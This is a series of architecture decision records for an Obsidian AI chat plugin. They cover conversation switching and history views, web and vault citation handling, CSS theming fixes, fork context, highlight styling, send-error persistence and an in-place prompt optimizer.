**Decision:** Repoint `onConvNameClick` at `openQuickSwitcher()`, which builds a fixed-position `.p-switcher` anchored to the header (kept under `.pythia-view` for style scoping). Sources are listed by recency with their forks indented; typing filters by title with the match highlighted; ↑/↓ move a selection, ↵ opens, Esc/outside-click closes; a hover `✕` deletes via the shared `deleteConversationWithConfirm()` (extracted from the old handler). `cmdBrowseConversations` in `main.ts` still constructs `ConversationSuggestModal`, so the palette keeps the fuzzy modal untouched.

**Alternatives rejected:** replacing the fuzzy modal (the plan explicitly keeps it as a separate surface); a full fuzzy-scoring match in the panel (a plain substring highlight is enough for the anchored quick-pick; the modal covers fuzzy search); appending to `document.body` (loses `.pythia-view` scoping).

**Consequence:** Fast, in-context switching with fork structure visible, without giving up the palette modal. Store-only reads; no data-model change. Date sub-lines use a small `formatConvDate` helper (today/yesterday/short date), reused by the in-panel history view.

### ADR-076 — In-panel history view (F10)

**Status:** Active (additive — the quick switcher and palette modal remain)

**Context:** The Final design adds a full-panel conversation browser: a header (`‹ back · Gespräche · search · +`), date groups (HEUTE/GESTERN/DIESE WOCHE/older), rows with a mono `Model · N Nachr. · ⑂ forks · ★ favorites` sub-line, forks indented under their source, the active conversation tinted, and hover-delete. It is the third switching surface alongside the anchored quick switcher (F9) and the command-palette modal.

**Decision:** A `history` header button opens `openHistoryView()`, which renders a `.p-history` overlay (`position: absolute; inset: 0`) over the panel — its own header (back/title/new), a search field, and a date-grouped list. Sources are listed by recency; `historyBucket()` labels each group; because the list is sorted, group headers emit on change. Forks are indented under their source with `git-branch`; source sub-lines show fork (`⑂`) and favorite (`★`) counts. Rows open a conversation (reusing `setActiveConversation`) or delete via the shared `deleteConversationWithConfirm()`. Escape or Back closes; torn down on view close/rebuild. Reuses `formatConvDate`/`abbreviateModel` and the switcher's search-row styles.

**Alternatives rejected:** a full `buildUI` view-mode swap (far more invasive — an overlay gives the same full-panel takeover without threading a mode through every render path); replacing the quick switcher or palette modal (the plan keeps all three surfaces); paginating/virtualizing the list (unnecessary at expected conversation counts — revisit if it grows).

**Consequence:** A browsable, grouped history with branch structure and per-conversation signal, without disturbing the chat render path. Store-only reads; no data-model change. A dedicated `history` header button is the entry point (a future `⋯` overflow menu could host it instead).

### ADR-077 — Web sources are deterministic; foreign citation markers stripped

**Status:** Active (refines ADR-072 for the web/research path)

**Context:** ADR-072 relied on the model emitting `⟦cite:note:…⟧` / `⟦cite:web:…⟧` markers. In practice models have strong, divergent native citation habits for web results — e.g. GPT-4o mini emits `【1†source】` — and ignore the requested `⟦cite:web:…⟧` format. The result: the model's markers leaked into the answer as raw text and no `WEB` sources row appeared, even though Tavily returned the sources deterministically in the `web_search` tool result.

**Decision:** Stop depending on the model to cite web results.
- **Capture sources deterministically.** `parseWebSourcesFromResult()` (pure, in `WebSearchService`) parses the `### N. Title` / `URL:` blocks of the formatted tool result. `sidebar` accumulates these per send in `pendingWebSources` (reset when the stream starts, appended in the `web_search` tool-call branch) and merges them into the message's sources via `appendWebSources()` (deduped by URL, numbered after any vault citations, bare domain as the display title, full URL kept in `ref` for opening). The existing `renderSourcesRow` then shows the `WEB` row.
- **Stop instructing web citations.** The `<recent_context>` block and the tool-result header no longer ask the model to emit markers or a sources list (which also avoids duplicate web sources when a model *does* comply).
- **Strip foreign markers.** `stripForeignCitations()` removes `【…†…】`-style markers before rendering AI content and in `stripCitationMarkers` (note export). Only fullwidth brackets containing a `†` are removed, so ordinary CJK `【…】` text is untouched.
- **Vault citations stay model-declared** (`⟦cite:note:…⟧`) — there is no competing native habit there, and the note path isn't otherwise recoverable.

**Alternatives rejected:** mapping the model's `【N†source】` indices to Tavily results (the numbering isn't guaranteed to align across models); per-model citation-format prompts (brittle, endless); keeping the model-declared web markers (unreliable, and leaks raw text). 

**Consequence:** Research answers now show a clean `WEB` sources row built from the real Tavily results regardless of the model, and stray `【…†source】` noise no longer appears. Adds two pure, unit-tested helpers; no data-model change (`Message.sources` already existed).

### ADR-078 — Frameless code blocks: neutralise the `--code-background` token, don't just override the selector

**Status:** Active (fixes the incomplete ADR-066 frameless code block)

**Context:** ADR-066 made AI code blocks "frameless" (white background, no border) by overriding `.pythia-view .p-code-frame > pre { background: var(--background-primary) }`. In practice a grey fill persisted. Obsidian (and themes) paint code from the `--code-background` CSS variable, read by core `pre`/`code` rules and by any theme-supplied wrapper element. A selector override only wins where our selector actually matches and out-ranks the other rule; it does nothing when the grey is contributed by a nested element or a rule carrying `!important`/hardcoded `background-color`.

**Decision:** Attack the token, not just the selector.
- **Redefine the token at the view scope:** `.pythia-view { --code-background: var(--background-primary) }`. Anything downstream that reads `--code-background` (core rules, theme wrappers, nested `code`/`span`) now resolves to the panel background — the actual override channel.
- **Belt-and-braces explicit pin:** `.pythia-view .p-code-frame > pre`, its `code`, and any `code span` also set `background`/`background-color: var(--background-primary) !important` and `border/box-shadow: none !important`, defeating themes that hardcode `background-color` on `<pre>`/`<code>` instead of using the token.

**Scope guard:** inline single-backtick code (`--background-secondary`) and summary-card `pre` (`--background-secondary`, explicit) set their backgrounds directly, not via `--code-background`, so both are untouched by the token redefinition.

**Alternatives rejected:** raising selector specificity further (still loses to a nested element that reads the token); `!important` on the selector alone (misses wrappers we don't select). Redefining the token covers every reader in one line.

**Consequence:** AI code blocks are reliably frameless across themes. Overriding a design token — rather than chasing individual selectors — is the durable pattern for Obsidian-core/theme fills; prefer it whenever core paints from a documented CSS variable.

### ADR-079 — A fork injects the branched-from passage as context, not just the source summary

**Status:** Active (complements ADR-042 / ADR-058 / ADR-060)

**Context:** A fork carried only the *whole-conversation* summary of its source (`forkedFromSummary` → `<previous_conversation_summary>`, ADR-042/058/060). But a fork is started from a **specific selected passage**, and that passage was used only for display (the fork banner and the source's accent origin-mark) — never sent to the model. So the fork knew the broad topic but not the exact point being drilled into. Reported case: a conversation about Germany, forked from the closing "…complex history and robust cultural identity…" sentence, then asked "Name other countries with a similar complex history." The summary carried enough for the model to name Germany, but the answer read as generic — the model was never told *which* passage "similar" pointed back to. (The summary path itself was working; this is the missing second half.)

**Decision:** `buildSystemPrompt` now also emits a `<forked_from_excerpt>` block, framed by `FORKED_EXCERPT_INSTRUCTION`, whenever `conversation.forkedFromSelection` is set. It sits **after** the summary block: the summary gives the topic, the excerpt names the specific anchor the opening question ("this", "these", "similar", "others like it") refers back to. The field was already captured at fork time (`main.ts`) and already persisted — this only routes it into the prompt. No data-model, settings, or locale change; the context-bar token estimate (`buildSystemPrompt(conv)` in `sidebar.ts`) reflects the added block automatically.

**Relation to ADR-042:** ADR-042 removed *pre-filling the compose box* with the selection (a UX annoyance — the user had to delete it). Giving the selection to the **model** as system-prompt context is a different, purely additive mechanism and does not reintroduce that behavior — the input box still starts empty.

**Alternatives rejected:** seeding the selection as a fake first user message (pollutes the visible transcript and the message history sent on every turn); merging it into the summary text (conflates two distinct things — the source's own summary vs. this branch's anchor — the same conflation ADR-058 untangled).

**Consequence:** A fork's first question now resolves its back-references against the exact passage, so branching from a specific point stays on that point instead of drifting to the generic topic. Covered by three `ContextBuilder` unit tests (excerpt block present + framed; summary-before-excerpt ordering; absent when no selection).

### ADR-080 — Fork anchor meta line shows the summary's generation date

**Status:** Active (extends ADR-058 / ADR-059)

**Context:** The inline branch-back fork anchor (ADR-058) closes with a `.p-fork-anchor-meta` line that read `N Nachrichten · Model · Öffnen →`. The model ID there was low-value — the same abbreviated model already shows in the quick switcher and history sub-lines — while the one fact the anchor's summary could not convey was *how current* it is. The top-of-conversation summary cards already surface this (`formatSummaryTimestamp(updatedAt)` in the card header, ADR-054), but the fork anchor — which renders the very same `summaryText` / `favoritesSummary.text` — did not, so a reader at the origin snippet had no way to tell a fresh synthesis from a stale one.

**Decision:** The meta line now appends the summary's generation date after the model: `N Nachrichten · Model · <date · time> · Öffnen →`, reusing `formatSummaryTimestamp` for parity with the summary cards. The anchor prefers the favorites synthesis over the conversation summary (ADR-059 precedence), so `buildForkAnchor` tracks which one it displays (`summaryKind`) and shows the matching timestamp (`favoritesSummary.updatedAt` vs `summaryUpdatedAt`). Model and date are emitted **only when a summary exists**; an un-summarized fork collapses to `N Nachrichten · Öffnen →`. No data-model, settings, or locale change — both timestamps were already stored.

**Confirmed invariant:** the anchor and the top-of-conversation summary bar read the same fields on the same `Conversation` object, so regenerating a summary from either surface (the anchor's long-press menu or a card's refresh button) updates both; the date reflects that shared state.

**Alternatives rejected:** replacing the model outright (loses the at-a-glance provider cue when several forks branch from one source); a relative "vor 3 Tagen" format (diverges from the absolute `formatSummaryTimestamp` the cards already use).

**Consequence:** A reader scanning origin snippets can tell how fresh each branch's summary is without opening the fork, and the anchor stays visually consistent with the summary cards. Pure presentation change in `buildForkAnchor`; no test surface added.

### ADR-081 — Turn labels anchor the day on the first user turn of each new day

**Status:** Active (extends ADR-067)

**Context:** ADR-067 gave every message a mono micro-label carrying the time (`DU · HH:MM`, `PYTHIA · MODEL · HH:MM`). Time-only is ambiguous the moment a conversation spans more than one day or is reopened later — a bare `10:28` says nothing about *which* day. The date was always available (`Message.timestamp` is full ISO 8601); it just wasn't surfaced anywhere in the transcript.

**Decision:** The first user turn of each new calendar day inserts an absolute date between `DU` and the time (`DU · 27 Aug 2026 · HH:MM`); same-day turns stay time-only. The very first message of a conversation also gets the date (no prior message — it anchors the start). `isFirstMessageOfDay(msg)` locates the message in `activeConversation.messages` and compares its local day to the previous message's (any role), so it holds in both the full-rebuild and incremental-append render paths without threading a "prev" argument. `formatTurnDate()` renders `day numeric · short month · numeric year` via `toLocaleDateString`.

**Scope:** user turns only. In normal use the user always initiates, so a day's first message is a user turn; an assistant-first day (not reachable through the compose flow) would not be tagged, which is acceptable for a day *anchor*.

**Alternatives rejected:** a full-width date separator row between turns (heavier DOM + a new locale string; the inline label reads as part of the turn a user already scans); reusing `formatConvDate`'s relative "Heute/Gestern" (relative labels drift — "Heute" becomes wrong the next day, defeating the point of a stable date; absolute with year stays correct on reopen).

**Consequence:** A transcript scanned top-to-bottom now shows exactly where each day begins, with no clutter on same-day turns. Pure presentation change in `renderTurnLabel` + two private helpers; no data-model, settings, locale, or test surface added.

### ADR-082 — On-accent label text adapts to the user's accent luminance

**Status:** Active

**Context:** Solid `--color-accent` fills (the Send button, active `.p-tool-btn.is-active`, active `.p-effort-seg-btn.active`) drew their label with `color: var(--text-on-accent)`. Obsidian ships `--text-on-accent` (and `--text-on-accent-inverted`) but the value is **static** — the theme fixes it (white in the default theme) and never recomputes it from the user's chosen `--color-accent`. A pale or mid-tone accent (reported: a mid purple on the "Senden" button) therefore rendered those labels at poor contrast, near-illegible. Obsidian never decides *which* of the two on-accent tokens to use; that decision was missing.

**Decision:** Add `PythiaSidebarView.applyAccentContrast()`. It resolves `--color-accent`, `--text-on-accent`, and `--text-on-accent-inverted` to concrete rgb by setting each on a hidden probe `<span>` and reading `getComputedStyle(probe).color` (the browser normalizes hex/`hsl()`/named forms to `rgb()`), then sets `--p-on-accent` on the `.pythia-view` root to whichever token has the higher **WCAG contrast ratio** against the accent (pure functions in `services/color.ts`: `parseRgb`, `relativeLuminance`, `contrastRatio`, `betterOnAccent`). The three CSS rules now read `color: var(--p-on-accent, var(--text-on-accent))`, so the theme token still applies until (and if) JS sets the variable — no flash, safe fallback. It runs in `buildUI()` and re-runs on Obsidian's `css-change` workspace event, so switching accent/theme in Appearance settings updates the labels live without reopening the view.

**Why Obsidian's own tokens (not pure #fff/#000):** keeps the fix theme-native — a theme that styles `--text-on-accent-inverted` as, say, a dark navy is honored. Because the choice is made by *measured* contrast (not an assumption that the tokens are pure black/white), it stays correct even if a theme customizes or swaps them; if a token is undefined the probe falls back to `#fff`/`#000` in the `var()` default.

**Scope:** solid accent fills only. Accent *tints* — the user bubble (`color-mix(--color-accent 12%, --background-primary)` with `--text-normal`), highlighter marks, hover washes — already pair with readable text and are untouched.

**Alternatives rejected:** hardcoding pure black/white (guarantees contrast but bypasses theme on-accent styling — the point of choosing Option A was to stay native); a CSS-only solution (CSS cannot branch on a custom property's luminance); parsing the raw `--color-accent` token string (fragile across hex/hsl/named/var-reference forms — the probe sidesteps all of it).

**Consequence:** On-accent labels stay legible across any user accent and update live on theme changes. New pure module `services/color.ts` with 13 unit tests (parse, luminance, contrast, and the token-choice decision incl. the reported mid-purple case and non-black/white theme tokens). Any future solid-accent surface must use `var(--p-on-accent, var(--text-on-accent))`, not bare `--text-on-accent` (noted in design.md).

### ADR-083 — Fork banner "branched from" link uses the standard span link pattern

**Status:** Active

**Context:** The fork banner's "branched from" link (`.pythia-fork-source-link`, `renderForkBannerEl`) was the extension's lone remaining clickable link built as an `<a>` element. Its rule already set `text-decoration: none`, but the link still rendered permanently underlined: Obsidian core styles anchors (`a`) at a specificity that out-ranks a bare `.pythia-fork-source-link` (0,1,0) plugin rule, so the underline came back at rest. It also used `--interactive-accent` rather than the design system's mandated `--color-accent`.

**Decision:** Build the link with `createSpan` instead of `createEl("a")`, and style it exactly like the extension's other in-panel links (`.p-source-web`, `.p-wikilink-name`): `color: var(--color-accent); cursor: pointer;` with underline only on `:hover`. A `<span>` carries no default underline, so the rest state is clean without scoping the selector under `.pythia-view` to beat core. The click handler is unchanged.

**Alternatives rejected:** scoping `.pythia-view a.pythia-fork-source-link` to out-specify core (works, but keeps a one-off `<a>` link that diverges from every other clickable link in the panel — the span *is* the house pattern); keeping `<a>` with `text-decoration: none !important` (fights the cascade with `!important`, which the codebase avoids).

**Consequence:** The link matches the rest of the UI — no stray underline at rest, underline on hover, accent color from the standard token. Establishes the rule (noted in design.md) that in-panel links are spans, never `<a>` elements. The one other `createEl("a")` (a tool-call chip file link in `onToolCall`) is out of scope here and can follow if it shows the same artifact.

### ADR-084 — Fork banner renders above the summary cards

**Status:** Active

**Context:** On a forked conversation's first paint, `renderMessages` laid out the top of the scroll as: context inspector → summary cards ("Speisekarten") → fork banner ("Verzweigt von…") → messages. But the fork banner is the primary *orientation* cue for a fork — it says where this branch came from and links back to the source — while the summary cards are secondary reference. Placing the banner below the summaries pushed it away from the first message and buried the "where am I" signal under content.

**Decision:** Reorder the full-rebuild block in `renderMessages` so the fork banner (`renderForkBannerEl`, rendered only when `conv.forkedFromId` is set) comes directly after the context inspector and before the `.p-summary-cards` container. New vertical order: context inspector → fork banner → summary cards → messages. Both the banner and the summary container are direct children of `messagesEl` appended in call order; no CSS sibling/adjacency selectors reference either, and `summaryCardsEl` is still assigned before `renderSummaryCards()` reads it, so the move is purely positional.

**Consequence:** A fork opens with its provenance banner adjacent to the first message and above the summaries, matching how the branch is meant to be read. Non-forks are unaffected (no banner). Pure ordering change; no data-model, CSS, or test change.


### ADR-085 — Favorite and Fork are assistant-only in the selection toolbar

**Status:** Active

**Context:** The selection toolbar (Copy · Favorite/Unfavorite · Branch/Fork · Insert · Inbox) appeared for any text selection inside `messagesEl`, including a **user prompt bubble** (`.p-msg-user`). Both Favorite (`onFavoriteSelection`) and Fork (`onForkConversation`) resolve their target by `data-msg-id` and fall back to `.p-bubble` as the body — the user row carries a `data-msg-id`, so favoriting or forking from one's *own* prompt was in fact possible, not blocked. Neither makes sense: a favorite highlights a passage of the model's answer worth keeping; a fork branches from a point in the model's reasoning (its selection becomes the `<forked_from_excerpt>` anchor for the branch). Anchoring either to the user's own prompt is meaningless.

**Decision:** `handleSelectionChange` now detects whether the selection's `commonAncestorContainer` is within a `.p-msg-user` row and, if so, hides `favBtn` and `forkBtn` (the fork button is now held on `this.forkBtn` for that toggle); Copy / Insert / Inbox stay visible for the user's own text. Defense in depth: `onFavoriteSelection` and `onForkConversation` also early-return when the resolved message row has class `p-msg-user`, so the actions are impossible even if a button is reached another way. Assistant messages (`.p-msg-ai`) are unaffected.

**Consequence:** Favorite and Fork are assistant-content-only, both in what the toolbar offers and in what the handlers permit — matching their meaning (a saved highlight / a branch excerpt from the model's output). No data-model or locale change; existing favorites on user bubbles (if any were created before this) remain tappable to unfavorite. Verified via build/lint/tests; no new unit test (DOM-selection behavior in the view class has no harness).


### ADR-086 — Favorites and fork origins use custom elements, not `<mark>`

**Status:** Active (supersedes the accent-on-`<mark>` mechanism of ADR-064 / ADR-065)

**Context:** Favorites and fork origins were both painted as `<mark>` elements (`ui/HighlightPainter.ts`, shared `paintRange`), differing only by class (`p-highlight` yellow vs `p-fork-origin` accent). The fork was meant to render in the accent color, but kept showing yellow. Root cause: `<mark>` is styled by Obsidian core and community themes (`.markdown-rendered mark`, `--text-highlight-bg`), and those stylesheets load **after** the plugin's. ADR-064/065 tried to win the cascade by scoping `.pythia-view mark.p-fork-origin` (0,2,1) to beat the (0,1,1) core rule — but that only defeats that one selector; any theme that styles `mark` more specifically or with `!important` reverted the fork to yellow, and on engines without `color-mix` the accent declaration was dropped to the yellow fallback anyway. The accent *value* was never the problem — painting onto `<mark>` was.

**Decision:** Wrap favorites in a **`<pythia-favorite>`** custom element and fork origins in **`<pythia-fork>`** (hyphenated, spec-valid custom-element names) instead of `<mark>`. `paintRange` gained a `tagName` parameter (default `pythia-favorite`; forks pass `pythia-fork`). A custom element has **no** theme rules targeting it, so `.pythia-view pythia-fork { background: color-mix(in srgb, var(--color-accent) 25%, transparent) }` applies with no specificity contest and no scoping tricks; `--text-highlight-bg` remains the no-`color-mix` fallback. Favorites keep `--text-highlight-bg` (yellow). Element classes (`p-highlight` / `p-fork-origin`) and data attributes (`data-fav-id` / `data-fork-id`) are retained for JS identification and the flash state; all querySelectors are now class-based (`.p-highlight` / `.p-fork-origin`), element-agnostic. Both switched (not just forks) for a symmetric, element-targeted styling model, per the maintainer's call.

**Trade-offs:** custom elements carry no `<mark>` "highlighted reference" ARIA semantics — a minor accessibility loss accepted for the reliable styling. Bare names like `<fork>` were rejected in favor of hyphenated `pythia-*` (bare names are "unknown elements," not spec-valid custom elements, and risk a future standard tag). Injected only into the live DOM after render (never into stored markdown), so Obsidian's sanitizer is not involved and re-render repaints cleanly.

**Consequence:** Forks reliably render as an accent-tinted highlighter, visually distinct from yellow favorites, in every theme and Obsidian build — no cascade fight. `HighlightPainter` tests assert both wrapper tag names. Any future highlight kind should follow the same custom-element pattern rather than styling `<mark>`.

### ADR-087 — An errored or empty send keeps the user turn and discards partial replies

**Status:** Active

**Context:** `sendMessage()` pushed the user's `Message` into `conv.messages` but persisted nothing until a reply *completed* — the only `conversationStore.save(conv)` was in the success branch of `onComplete`. Two failure paths fell through that gap: (1) on a mid-stream error the handler called `finalize(partial)` — rendering the partial reply into the DOM but never adding it to `conv.messages` nor saving, so the visible reply vanished on the next full re-render and the user's own message was unpersisted (lost on a clean close or an iCloud/Sync reload); (2) an empty response (`!fullText`) removed the streaming row and returned, again leaving the user turn unsaved. The partial that was rendered had never been sent to the model as a real turn, so keeping it also desynced the visible transcript from the history the model actually sees.

**Decision:** Persist the user turn up front, and never keep a partial reply.
- Immediately after `conv.messages.push(userMsg)`, call `await conversationStore.save(conv)` so the user's message survives regardless of what the response does.
- On a stream **error**, drop the streaming row outright (no `finalize`), discarding any partial text. The user retries from a clean state. `createStreamingBubble`'s now-unused `getPartial()` was removed.
- On an **empty** response, keep the (already-saved) user turn and just remove the empty streaming row.

**Alternatives rejected:** persisting the partial reply as a real assistant message (it never reached the model, so it would mislead the next turn's context and imply a completed answer); keeping the partial visible but unsaved (the transcript would then differ from saved history and disappear on any rebuild); dropping the user message on empty/error (silently loses what the user typed). All three were put to the maintainer; "keep the user turn, discard the partial" was chosen.

**Consequence:** A failed or empty send no longer loses the user's message, and the transcript always matches saved history. One extra debounced save per send (coalesced with the reply's save on success).

### ADR-088 — Conversation eviction preserves insertion order of survivors

**Status:** Active

**Context:** `evictConversations()` returned the surviving conversations **re-sorted by `updatedAt` descending**, and `persistData()` assigns that back to `plugin.conversations`. The rest of the app treats the array as insertion-ordered — `onOpen()` and `handleDeleteConversation()` pick "the most recent" as `conversations[length - 1]` (the last-pushed). After any eviction (only once a vault exceeds `maxConversations`, default 200) the reorder silently made `[length - 1]` resolve to the **oldest** conversation, so the plugin would open / fall back to the wrong one, and the reordered array was then persisted to disk.

**Decision:** Use `updatedAt` only to *select* which unprotected conversations survive (the newest `slots`), then return survivors filtered from the original array so their relative order is unchanged. Protected conversations (starred or active in any leaf) are still always kept. The misleading docstring ("Returns the evicted list…") was corrected — the function returns survivors, not evictees.

**Consequence:** "Most recent = last array element" holds before and after an eviction. A regression test asserts survivor order and that `result.at(-1)` is the newest conversation.

### ADR-089 — Web-search citations reconciled by domain; inline web citing re-enabled

**Status:** Active (revises the "stop instructing web citations" decision of ADR-077; the deterministic-capture and foreign-marker-stripping parts of ADR-077 stand)

**Context:** ADR-077 stopped instructing the model to cite web results (to avoid leaked markers and duplicate sources) and captured Tavily sources deterministically. Two rough edges remained: (1) the `web_search` **tool description still told the model to "cite them inline,"** directly contradicting the `<recent_context>` block and tool-result header that said *not* to — an instruction the model receives on every research turn; (2) when a model *did* emit `⟦cite:web:<domain>⟧`, `parseCitations` stored it with `ref = <domain>` while `appendWebSources` deduped Tavily results by **full URL**, so the same site could list twice.

**Decision:** Make inline web citing a first-class, consistent path (the web analogue of ADR-072's note-citation rule), and dedupe by domain.
- **One shared instruction.** New `WEB_CITATION_INSTRUCTION` in `promptConstants` tells the model to append `⟦cite:web:<domain>⟧` after a web-derived statement and *not* to add its own sources list. Both `ContextBuilder`'s `<recent_context>` block and `WebSearchService`'s tool-result header reference it, and the `web_search` tool description is reworded to match — the three sites can no longer contradict.
- **Dedupe by domain.** `appendWebSources` now compares by normalized domain (new exported `webDomain()` helper) instead of full URL, so a model's bare-domain marker and Tavily's full-URL result for the same site collapse to one source. The first occurrence wins, which keeps the inline `⟦cite:web:…⟧` chip mapping intact.

**Alternatives rejected:** deterministic-only, i.e. keep forbidding inline web citation and strip any `⟦cite:web:…⟧` markers (simpler, but discards a citation the model volunteered and leaves web answers without inline chips); upgrading the kept source's `ref` to Tavily's full article URL (would break the `${kind}:${ref}` marker→source key used by `eachCitationSegment`, dropping the chip). Put to the maintainer; "reconcile by domain, allow inline" was chosen.

**Consequence:** Research answers can carry inline web chips like note citations, web sources never double-list, and the model receives one coherent citation instruction. `stripForeignCitations` (ADR-077) still removes `【…†…】` native-format noise; deterministic Tavily capture is unchanged.

### ADR-090 — Favorite/fork highlights use smsag.de's "highlighter marker" style

**Status:** Active (restyles the highlight surface of ADR-086; the custom-element mechanism of ADR-086 is unchanged)

**Context:** Favorites (`<pythia-favorite>`) and fork origins (`<pythia-fork>`) rendered as flat solid blocks — `background: var(--text-highlight-bg)` (yellow) and `color-mix(var(--color-accent) 25%, transparent)` respectively, with `border-radius: 2px`. The maintainer wanted them to read like the "highlighter" hover effect on the smsag.de homepage links, keeping each highlight's existing color. That site's `a:hover` rule is the classic marker effect: `border-radius: 1em 0 1em 0` (asymmetric, hand-drawn corners), a diagonal `linear-gradient(-100deg, …)` sweep of a pale ink at varying alpha, and `text-shadow: 1px 1px 1px #fff` for legibility over the ink.

**Decision:** Port the *shape* of that effect to both highlight elements while preserving their colors and making it Obsidian-theme-safe.
- **Marker sweep, own color.** Each element's `background` becomes `linear-gradient(-100deg, …)` built from its own token — `--text-highlight-bg` for favorites, `--color-accent` for forks — via `color-mix`. The gradient's peak stop is the full token value (favorite) or ≈30% accent (fork, matching the prior 25% tint), so the color is unchanged; lighter stops (12–45%) build the uneven sweep. A plain `background: <solid>` line precedes the gradient as the no-`color-mix` fallback.
- **Asymmetric corners.** `border-radius: 1em 0 1em 0`, with `box-decoration-break: clone` so the ink and corners stay clean across line wraps.
- **Theme-adaptive text-shadow.** `text-shadow: 1px 1px 1px var(--background-primary)` — a white halo in light themes (as on smsag.de), a dark halo in dark themes — instead of a hardcoded `#fff` that would look wrong on Obsidian dark themes.
- **Always visible, not hover-gated.** The marker is the resting appearance (not a `:hover` reveal): favorited/forked spans must stay findable in the transcript, which is the whole point of the feature.

**Alternatives rejected:** reveal-on-hover only (most literal copy of the site, but favorites/forks would be invisible at rest — only reachable via the navigator); recoloring favorites to smsag.de's blue (collides with the accent-blue fork highlight — the two would be indistinguishable); a hardcoded white text-shadow (breaks on dark themes). The hover-behavior and text-shadow questions were put to the maintainer; "always visible" + "adapt per theme" were chosen.

**Consequence:** Both highlights read as a hand-drawn highlighter marker in either theme, colors untouched, with no new elements or JS — a pure `styles.css` change to the two existing rules. The `p-highlight-flash` navigator-jump pulse is unchanged (it briefly fills solid, then settles back to the marker gradient).

### ADR-091 — Prompt optimization moves from a toolbar icon to the Send long-press menu

**Status:** Active (extends ADR-057's Send long-press menu)

**Context:** The inline prompt optimizer was launched from a dedicated wand icon in the input toolbar (`.p-optimize-btn`, one of attach/save/optimize/apply-template/research). The maintainer wanted the toolbar icon removed and the feature folded into the long-press menu on the **Send** button, alongside the two summary actions (ADR-057) — a third entry — to declutter the toolbar and group the "do something with my draft/conversation" actions in one place.

**Decision:** Remove the toolbar button and add a third `.p-send-menu` item.
- **Menu item.** `openSummaryMenu` gains an **Optimize prompt** entry (`sparkles` icon via `setIcon`, matching the menu's icon convention), after Summarize conversation / Summarize favorites. Its action runs the existing `OptimizationController.start()` (via `ensureInputExpanded()`), unchanged.
- **Disabled state.** Greyed (`.p-send-menu-item-disabled`) when the input is empty **or** no optimizer template (`settings.promptOptimizerTemplateId`) is configured — the maintainer chose the stricter of the offered conditions so the item never launches into an immediate no-op. (The other menu items likewise grey on "nothing to act on".)
- **Icon** is `sparkles` — already used in the empty-state welcome, so it renders in every Obsidian/Lucide version (chosen over `wand-sparkles`/`wand`).
- **Controller decoupling.** `OptimizationController`'s `optimizeBtnEl` dependency became optional and every use is guarded: there is no longer a toolbar button to reflect the in-progress "active" glow onto, so the in-message `.p-optimize-indicator` plus the disabled Send button are the sole progress feedback. Dead artifacts removed: the `optimizeBtnTooltip` i18n string and the `.p-optimize-btn` / `pythia-wand-pulse` CSS.

**Alternatives rejected:** disabling only on empty input while leaving the missing-template case to a click-time Notice (more discoverable, but the maintainer preferred never offering a dead action); keeping a toolbar button *and* the menu entry (defeats the declutter goal); a native Obsidian `Menu` (renders as a mobile bottom sheet, not anchored to Send — already rejected by ADR-057).

**Consequence:** The input toolbar drops one icon; prompt optimization, conversation summary, and favorites summary now live together in the Send long-press menu. No behavior change to the optimizer flow itself.

### ADR-092 — On-accent label falls back to pure black/white when theme tokens fail AA

**Status:** Active (fixes a gap in ADR-082)

**Context:** ADR-082 made accent-filled labels (Send button, active tool/effort pills) readable by computing `--p-on-accent` as whichever of the theme's two on-accent tokens (`--text-on-accent` / `--text-on-accent-inverted`) has the higher measured contrast on the user's accent. But that only ever chooses *between the two theme tokens* — when **both** read poorly on the accent (a pale/mid accent, or a theme whose "inverted" token is itself a low-contrast tint rather than black), the less-bad token is still unreadable. This is exactly what the user reported: the "Senden" label stayed low-contrast (dark purple on light purple) despite ADR-082.

**Decision:** Extract the choice into a pure, unit-tested `readableOnAccent(accent, tokens, aa = 4.5)` in `services/color.ts`, and add a **pure black/white fallback**. It keeps the highest-contrast theme token *only when it clears WCAG AA (4.5)* on the accent — so a theme that deliberately tints a still-readable label is respected — and otherwise sets `--p-on-accent` to pure `#ffffff` or `#000000`, whichever contrasts more, which is guaranteed readable on any accent. `applyAccentContrast()` now just resolves the accent + theme tokens via its probe span and delegates. The older `betterOnAccent()` (which could only pick between the two tokens) is removed. `--p-on-accent` still stores the CSS var string when a theme token wins, so the label tracks a later theme edit to that token.

**Alternatives rejected:** always force pure black/white regardless of the theme token (simplest and always readable, but discards a theme's intentional on-accent tint even when it reads fine — e.g. a conventional white label on a saturated accent that clears AA); lowering the AA threshold below 4.5 (would preserve more conventional white-on-accent labels but risks leaving borderline cases unreadable — 4.5 is the correct bar for the small 10px Send label, and the threshold is a parameter if it needs tuning).

**Consequence:** On-accent labels are readable on every accent and theme, not just the ones where one of the theme's two tokens happened to work. The decision is covered by `tests/color.test.ts` (including the both-tokens-poor case). No CSS or markup change — the same `color: var(--p-on-accent, …)` wiring from ADR-082 stands.

### ADR-093 — Prompt optimizer rewrites the input in place, not via an in-conversation preview

**Status:** Active (replaces the preview/confirm flow that shipped with the inline optimizer; the Send-menu entry point from ADR-091 stands)

**Context:** The optimizer rendered the flow *inside the conversation*: a ghost preview bubble of the original prompt, an "Optimizing…" indicator, then the optimized text as a result box with three buttons — **Use this** (which also *sent* the message), **Discard** (restore original), **Another version** (regenerate). That put a transient, message-shaped UI into the transcript for something that only ever targets the input box, coupled optimization to sending, and needed `MarkdownRenderer` + several `.p-msg-optimize-*` / `.p-optimize-*` rules.

**Decision:** Make it a direct, in-place edit of the prompt textarea. `OptimizationController.start()` now: reads the input, optimizes it with the settings framework (`defaultPromptFramework`), and **replaces the textarea content in place** — no preview/result/action UI, and it does **not** auto-send. The user then either presses Send or reverts.
- **Undo via the native stack.** The replacement uses `document.execCommand("insertText")` (select-all, then insert) rather than assigning `inputEl.value`, because only the former enters the textarea's native undo history — so **⌘Z** (desktop) and **iOS shake-to-undo** restore the original. A direct-assignment fallback covers engines where `execCommand` is unavailable (no native undo there — notably Android, which has no system undo gesture; accepted as a known gap per the maintainer, who preferred no extra Undo affordance).
- **Progress cue.** During the call the textarea and Send are disabled and the Send button shows the `optimizingIndicator` label (mirroring how it shows "Stopp" while streaming) — the in-conversation indicator is gone.
- **"Another version" is just re-running** the optimizer from the Send menu on the current input; the dedicated retry button is removed.
- The controller shed its `messagesEl` / `component` / `scrollToBottom` / `sendMessage` deps; removed CSS (`.p-msg-optimize-*`, `.p-optimize-*`) and four now-dead i18n keys (`useThisBtn`, `discardBtn`, `anotherVersionBtn`, `optimizingIndicatorFramework`).

